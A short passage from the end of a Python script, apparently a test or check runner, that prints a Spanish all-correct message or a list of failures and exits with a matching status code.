    print("\n" + ("TODO CORRECTO" if not failures else f"{len(failures)} FALLOS:\n- " + "\n- ".join(failures)))
    sys.exit(1 if failures else 0)
